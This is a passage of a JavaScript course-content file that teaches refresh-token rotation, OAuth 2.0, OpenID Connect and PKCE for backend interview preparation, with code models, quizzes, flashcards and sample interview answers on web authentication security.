        ] },
      ],
    },

    // ───────────────────────── Lesson 6
    {
      id: "refresh-oauth-oidc",
      title: "Refresh tokens, OAuth 2.0 and OpenID Connect",
      priority: "Should know",
      crash: false,
      minutes: 15,
      blocks: [
        { type: "predict", question: "An attacker steals Alice's refresh token and uses it once. Later Alice's app uses the same (now old) refresh token. With rotation and reuse detection, what should the server do?",
          code: `login            → rt1
attacker uses rt1 → new access token + rt2 (attacker keeps rt2)
Alice's app uses rt1 → ???`,
          options: ["Accept: rt1 is a real token", "Reject only Alice's request", "Detect reuse of rt1 and revoke the whole token family (rt2 too), forcing a fresh login", "Issue Alice a new rt2"], answer: 2,
          explain: `With <b>rotation</b>, each refresh token works once and is replaced. If a used token comes back, either Alice or the attacker has a copy, and the server can't tell who. The safe move is to revoke the entire family (every token descended from that login), so the attacker's rt2 dies too. Both must log in again; only Alice can.` },
        { type: "callout", kind: "why", title: "Why this matters", html: `<p>Senior interviews push past "JWT with 15 minute expiry": <i>then how does the user stay logged in? What if the refresh token is stolen? What's OAuth vs OpenID Connect? Why PKCE?</i> Priya's item (5) is exactly this. You don't need to implement an identity provider, but you must explain the flows correctly.</p>` },
        { type: "text", html: `<p><b>Refresh tokens.</b> A short-lived <b>access token</b> (minutes) goes on every API call; a long-lived <b>refresh token</b> (days) is used only at <code>POST /auth/refresh</code> to get a new access token. Store refresh tokens <b>server-side</b> (hashed, like passwords, but a fast SHA-256 is fine because they're long random values), so you can revoke them. Send them in an HttpOnly, Secure, SameSite cookie scoped to the refresh path. <b>Rotate</b> on every use and detect reuse.</p>
          <p><b>OAuth 2.0</b> (RFC 6749) is about <b>delegated authorization</b>: letting an app call an API on a user's behalf without seeing their password ("TaskFlow may read your Google Calendar"). The output is an <b>access token</b> for that API. The recommended flow for web and mobile apps is <b>Authorization Code with PKCE</b> (RFC 7636): the app sends a hash of a random secret (code challenge) at the start and proves it knows the secret (code verifier) when exchanging the code, so a stolen code is useless. The <b>implicit flow</b> and the <b>password grant</b> are deprecated by the OAuth 2.0 Security Best Current Practice (RFC 9700).</p>
          <p><b>OpenID Connect (OIDC)</b> is a layer on top of OAuth 2.0 for <b>authentication</b>: "Login with Google". It adds an <b>ID token</b> (a JWT about the user: <code>sub</code>, <code>email</code>, <code>iss</code>, <code>aud</code>, <code>nonce</code>) for <i>your app</i> to read. Rule: the ID token tells your app who logged in; the access token is for calling APIs. Don't send ID tokens to APIs as access tokens.</p>` },
        { type: "callout", kind: "analogy", title: "Frontend analogy", html: `<p>The access/refresh pair is like a short cache TTL plus a background revalidate in React Query / SWR: the cheap thing expires fast, a separate mechanism quietly renews it. <b>Where it breaks:</b> a stale cache shows old data; a stolen refresh token mints new credentials for an attacker, so it needs rotation, reuse detection and server-side revocation that no cache ever needs.</p>` },
        { type: "stepper", title: "Login with Google: Authorization Code + PKCE (OIDC)", note: "TaskFlow is the client; Google is the authorization server.",
          steps: [
            { label: "1. Start", html: "TaskFlow creates a random <code>code_verifier</code>, its SHA-256 <code>code_challenge</code>, a <code>state</code> and a <code>nonce</code>, then redirects the browser to Google's authorize URL with <code>response_type=code</code>, <code>scope=openid email</code>.", lanes: { browser: ["→ accounts.google…/authorize"], taskflow: ["verifier, state, nonce saved"], google: [] } },
            { label: "2. User signs in at Google", html: "The password goes to Google, never to TaskFlow. The user consents to the scopes.", lanes: { browser: ["login + consent"], taskflow: [], google: ["user authenticated"] } },
            { label: "3. Redirect back with a code", html: "Google redirects to TaskFlow's callback with <code>?code=…&amp;state=…</code>. TaskFlow checks <code>state</code> matches (CSRF defence for the login flow).", lanes: { browser: ["→ /auth/callback?code"], taskflow: ["state ✓"], google: [] } },
            { label: "4. Back-channel exchange", html: "TaskFlow's server POSTs the code + <code>code_verifier</code> to Google's token endpoint. Google checks SHA-256(verifier) = challenge (PKCE).", lanes: { browser: [], taskflow: ["POST /token (code, verifier)"], google: ["PKCE ✓"] } },
            { label: "5. Tokens", html: "Google returns an <b>ID token</b> (JWT) and an access token. TaskFlow verifies the ID token: signature via Google's JWKS, <code>iss</code>, <code>aud</code> = our client id, <code>exp</code>, <code>nonce</code>.", lanes: { browser: [], taskflow: ["ID token ✓ sub, email"], google: ["→ id_token, access_token"] } },
            { label: "6. Own session", html: "TaskFlow finds or creates the user by Google's <code>sub</code> (not email) and issues <b>its own</b> session / access + refresh tokens. From here on it's lessons 3–5.", lanes: { browser: ["cookie set"], taskflow: ["user 42 logged in"], google: [] } },
          ] },
        { type: "code", run: true, lang: "js", label: "Refresh-token rotation with reuse detection (pure JS model)", code: `// Refresh-token rotation with reuse detection (in-memory model)
const store = new Map(); // tokenId → { family, used }
let n = 0;
function issue(family) {
  const id = \`rt\${++n}\`;
  store.set(id, { family, used: false });
  return id;
}
function refresh(id) {
  const t = store.get(id);
  if (!t) return "401 unknown token";
  if (t.used) {
    // A used token came back: someone has a stolen copy. Kill the whole family.
    for (const [k, v] of store) if (v.family === t.family) store.delete(k);
    return "401 reuse detected → family revoked";
  }
  t.used = true;
  return \`200 new access token + \${issue(t.family)}\`;
}

const first = issue("alice-laptop");
console.log("login           →", first);
console.log("app refreshes   →", refresh(first));      // rt1 used, rt2 issued
console.log("attacker replays→", refresh(first));      // rt1 again!
console.log("app refreshes   →", refresh("rt2"));      // rt2 was revoked too`,
          output: `login           → rt1
app refreshes   → 200 new access token + rt2
attacker replays→ 401 reuse detected → family revoked
app refreshes   → 401 unknown token`,
          note: "In a real store: a <code>refresh_tokens</code> table with <code>token_hash</code>, <code>family_id</code>, <code>user_id</code>, <code>expires_at</code>, <code>used_at</code>, <code>revoked_at</code>. Real ids are 32 random bytes, not <code>rt1</code>. Watch for a race: two tabs refreshing at once look like reuse; many teams allow a few seconds of grace." },
        { type: "list", style: "mistakes", title: "Common mistakes", items: [
          "Long-lived access tokens instead of short access + revocable refresh tokens.",
          "Refresh tokens stored only on the client as JWTs, with no server record to revoke.",
          "Saying \"OAuth is for login\": OAuth is delegated authorization; OIDC adds authentication.",
          "Using the implicit flow or the password grant in new apps.",
          "Not checking <code>state</code>, <code>nonce</code>, <code>aud</code> and <code>iss</code> on the OIDC callback.",
          "Linking accounts by email instead of the provider's stable <code>sub</code>.",
        ] },
        { type: "interviewer", level: "Senior", priority: "Should know", q: "Explain OAuth 2.0 vs OpenID Connect, and why PKCE exists.",
          short: `<p>OAuth 2.0 is delegated authorization: a client gets an access token to call an API on a user's behalf without their password. OpenID Connect sits on top and adds authentication: an ID token, a signed JWT telling the client who the user is, with <code>iss</code>, <code>aud</code>, <code>nonce</code> to verify. For browsers and mobile the flow is authorization code with PKCE: the client commits to a hashed random verifier up front and reveals it at the token exchange, so an intercepted code can't be redeemed. Implicit and password grants are deprecated.</p>`,
          wrong: `<p>"OAuth gives you the user's identity, so OIDC isn't needed." (Plain OAuth access tokens aren't meant for the client to read identity from.)</p>`,
          followup: "Your SPA can't keep a client secret. How does it still use the code flow safely?" },
        { type: "interviewer", level: "Senior", priority: "Should know", q: "Design refresh tokens for TaskFlow.",
          short: `<p>Access tokens: 15-minute JWTs in memory. Refresh tokens: 32 random bytes in an HttpOnly, Secure, SameSite=Strict cookie scoped to <code>/v1/auth/refresh</code>, stored server-side as a SHA-256 hash with user, family id and expiry. Each refresh rotates the token; reuse of a used token revokes the family and logs a security event. Logout revokes the family; "log out everywhere" revokes all of the user's families. Password change does the same.</p>` },
        { type: "exercise", kind: "guided", title: "Make a PKCE pair", html: `<p>In Node, create a <code>code_verifier</code> (32 random bytes, base64url) and its S256 <code>code_challenge</code>. Which one goes in the authorize redirect?</p>`,
          solution: `<pre>import { randomBytes, createHash } from "node:crypto";
const verifier = randomBytes(32).toString("base64url");
const challenge = createHash("sha256").update(verifier).digest("base64url");
// redirect: ...&amp;code_challenge=\${challenge}&amp;code_challenge_method=S256
// token exchange: code_verifier=\${verifier}</pre>
<p>The <b>challenge</b> goes in the redirect (it's public); the <b>verifier</b> stays with the client until the back-channel token request.</p>` },
        { type: "exercise", kind: "independent", title: "Refresh table and endpoint", html: `<p>Write the SQL migration for <code>refresh_tokens</code> and pseudocode for <code>POST /v1/auth/refresh</code> with rotation and reuse detection in one transaction.</p>`,
          solution: `<pre>CREATE TABLE refresh_tokens (
  id INTEGER PRIMARY KEY, user_id INTEGER NOT NULL REFERENCES users(id),
  family_id TEXT NOT NULL, token_hash TEXT NOT NULL UNIQUE,
  expires_at TEXT NOT NULL, used_at TEXT, revoked_at TEXT);
CREATE INDEX idx_refresh_family ON refresh_tokens (family_id);

-- pseudocode, inside BEGIN … COMMIT
row = SELECT * FROM refresh_tokens WHERE token_hash = sha256(cookie)
if !row or row.revoked_at or row.expires_at &lt; now → 401
if row.used_at → UPDATE … SET revoked_at = now WHERE family_id = row.family_id; 401
UPDATE … SET used_at = now WHERE id = row.id
INSERT new token (same family_id); set cookie; return new access token</pre>
<p>The transaction stops two parallel refreshes from both succeeding with the same token (Chapter 8).</p>` },
        { type: "quiz", questions: [
          { q: "What does OIDC add on top of OAuth 2.0?", options: ["Encryption", "An ID token and a standard way to authenticate the user", "Refresh tokens", "CORS"], answer: 1, explain: "OIDC = identity layer: ID token (JWT), <code>openid</code> scope, userinfo endpoint, discovery." },
          { q: "What does PKCE protect against?", options: ["XSS", "An intercepted authorization code being exchanged by someone else", "Password reuse", "SQL injection"], answer: 1, explain: "Only the client that created the verifier can redeem the code." },
          { q: "Why rotate refresh tokens?", options: ["Smaller tokens", "Each token works once, so reuse reveals theft and lets you revoke the family", "Faster verification", "Required by JWT"], answer: 1, explain: "Rotation + reuse detection turns a silent long-lived theft into a detectable event." },
          { q: "Which OAuth flow should a new SPA use?", options: ["Implicit", "Resource owner password", "Authorization code + PKCE", "Client credentials"], answer: 2, explain: "RFC 9700 (OAuth 2.0 Security BCP) recommends code + PKCE; implicit and password grants are deprecated. Client credentials is for machine-to-machine." },
        ] },
        { type: "list", style: "takeaways", title: "Takeaways", items: [
          "Short access token + long, server-stored, rotating refresh token.",
          "Reuse of a used refresh token → revoke the whole family.",
          "OAuth 2.0 = delegated authorization (access tokens); OIDC = authentication (ID token).",
          "Use authorization code + PKCE; implicit and password grants are deprecated.",
          "Verify ID tokens (<code>iss</code>, <code>aud</code>, <code>exp</code>, <code>nonce</code>, signature via JWKS) and link users by <code>sub</code>.",
        ] },
        { type: "list", style: "checklist", title: "You can now…", items: [
          "Explain the access/refresh split and design a rotation scheme.",
          "Walk through \"Login with Google\" step by step, including state, nonce and PKCE.",
          "Tell OAuth from OIDC in one sentence each.",
        ] },
        { type: "refs", links: [
          { title: "RFC 6749: OAuth 2.0", url: "https://www.rfc-editor.org/rfc/rfc6749" },
          { title: "RFC 7636: PKCE", url: "https://www.rfc-editor.org/rfc/rfc7636" },
          { title: "RFC 9700: OAuth 2.0 Security Best Current Practice", url: "https://www.rfc-editor.org/rfc/rfc9700" },
          { title: "OpenID Connect Core 1.0", url: "https://openid.net/specs/openid-connect-core-1_0.html" },
          { title: "OAuth 2.0 for Browser-Based Applications (IETF draft)", url: "https://datatracker.ietf.org/doc/draft-ietf-oauth-browser-based-apps/" },
        ] },
      ],
    },
  ],

  flashcards: [
    { q: "Authentication vs authorization?", a: "<p>Authn: who are you (login, token check). Authz: may this user do this action on this resource (ownership, role), on every request.</p>" },
    { q: "401 vs 403?", a: "<p>401: no/invalid/expired credentials, send <code>WWW-Authenticate</code>. 403: known user, not allowed. 404 can hide others' resources.</p>" },
    { q: "How to store passwords?", a: "<p>Slow salted hash: Argon2id, scrypt or bcrypt (OWASP order). Store params + salt; async API; constant-time compare.</p>" },
    { q: "What is a salt for?", a: "<p>Unique random bytes per password: identical passwords hash differently and precomputed tables don't work. Not secret.</p>" },
    { q: "bcrypt gotcha?", a: "<p>Only the first 72 bytes of input count. Set a max length or use Argon2id/scrypt.</p>" },
    { q: "Is a JWT encrypted?", a: "<p>No. header.payload.signature, base64url: anyone can read the payload. The signature proves integrity and origin.</p>" },
    { q: "Three JWT verification musts", a: "<p>Pin the algorithm (no <code>none</code>), verify the signature, check <code>exp</code> (and <code>iss</code>/<code>aud</code> for external issuers).</p>" },
    { q: "Sessions vs JWT in one line each", a: "<p>Session: random id in a cookie, state on server, instant logout. JWT: signed claims, no lookup, can't revoke before <code>exp</code>.</p>" },
    { q: "HttpOnly / Secure / SameSite?", a: "<p>HttpOnly: JS can't read. Secure: HTTPS only. SameSite: Strict/Lax/None, controls cross-site sending (CSRF).</p>" },
    { q: "What is CSRF and the defences?", a: "<p>Another site makes the browser send a request with your cookies. Defences: SameSite, CSRF token, Origin check; GET never changes state.</p>" },
    { q: "BOLA / IDOR?", a: "<p>OWASP API1:2023: accessing other users' objects by changing ids. Fix: owner-scoped queries / ownership check on every access.</p>" },
    { q: "Where does ownerId come from on create?", a: "<p>The verified identity (<code>req.user.id</code>), never the request body.</p>" },
    { q: "Refresh token rotation?", a: "<p>Each refresh token works once and is replaced; reuse of an old one revokes the whole family.</p>" },
    { q: "OAuth vs OIDC; PKCE?", a: "<p>OAuth: delegated authorization (access token). OIDC: authentication (ID token). PKCE: hashed verifier so a stolen code can't be redeemed.</p>" },
  ],

  boss: [
    { level: "Beginner", priority: "Must know", q: "What's the difference between 401 and 403? Give TaskFlow examples.",
      short: `<p>401 means I can't tell who you are: no token, tampered or expired. It comes with <code>WWW-Authenticate: Bearer</code> and the client should log in or refresh. 403 means I know who you are and you're not allowed, like a member calling an admin endpoint. For another user's task TaskFlow answers 404 so it doesn't confirm the id exists.</p>` },
    { level: "Beginner", priority: "Must know", q: "Why not hash passwords with SHA-256?",
      short: `<p>SHA-256 is built to be fast, so attackers with GPUs can test huge numbers of guesses per second against a leaked hash. Password hashes must be deliberately slow and salted, ideally memory-hard: Argon2id, scrypt or bcrypt with tuned cost. Salting alone doesn't fix speed.</p>`,
      wrong: `<p>"SHA-256 is irreversible, so it's safe."</p>` },
    { level: "Intermediate", priority: "Must know", q: "Walk me through what your <code>requireAuth</code> middleware does.",
      short: `<p>Reads <code>Authorization</code>, requires the <code>Bearer</code> scheme, verifies the JWT with a pinned algorithm and the secret from config, checks <code>exp</code>, then sets <code>req.user = { id, role }</code> from the claims. Any failure throws a 401 with <code>WWW-Authenticate: Bearer</code> through the normal error handler. It's mounted on the whole tasks router so no route can forget it. It doesn't decide ownership; the service does.</p>` },
    { level: "Intermediate", priority: "Must know", q: "localStorage or HttpOnly cookie for tokens? What are the risks of each?",
      short: `<p>localStorage is readable by any script on the origin, so one XSS steals the token for use anywhere. An HttpOnly cookie can't be read by script, but it's sent automatically, so I need SameSite and a CSRF token or Origin check on writes. I prefer an HttpOnly, Secure, SameSite cookie for the session or refresh token and keep the short access token in memory. XSS still needs fixing at the source with encoding and CSP.</p>` },
    { level: "Intermediate", priority: "Must know", q: "A user reports they can see another customer's invoice by changing the id in the URL. What happened and how do you fix it everywhere?",
      short: `<p>That's BOLA/IDOR: the endpoint authenticates but doesn't check ownership. Fix this endpoint by scoping the query to the caller's account or loading and checking the owner, answering 404. Then fix the class of bug: make services take the user as a required argument, audit every route that takes an id (including exports and nested routes), add two-user tests to CI, and check the logs for past abuse.</p>` },
    { level: "Senior", priority: "Should know", q: "We use 1-hour JWTs. Security asks for instant revocation when an employee is fired. Options?",
      short: `<p>JWTs can't be recalled by themselves, so the options are: shorten access tokens to a few minutes and revoke the refresh token family (revocation within minutes, no per-request lookup); add a per-user <code>token_version</code> or deny-list checked per request with a short cache (near-instant, adds state and a lookup); or move browser clients to server-side sessions. I'd usually combine short access tokens, revocable refresh tokens and a version check on sensitive routes.</p>` },
    { level: "Senior", priority: "Should know", q: "Add \"Login with Google\" to TaskFlow. What do you build and verify?",
      short: `<p>OIDC authorization code flow with PKCE. Start: generate verifier, challenge, state and nonce, redirect to Google. Callback: check state, exchange code plus verifier on the back channel, verify the ID token signature via Google's JWKS plus <code>iss</code>, <code>aud</code>, <code>exp</code> and <code>nonce</code>. Link the account by Google's <code>sub</code>, not by email, then issue TaskFlow's own session or tokens. Google's access token is only kept if we call Google APIs.</p>`,
      wrong: `<p>"Get the user's email from Google's access token and log them in by email."</p>` },
  ],
});
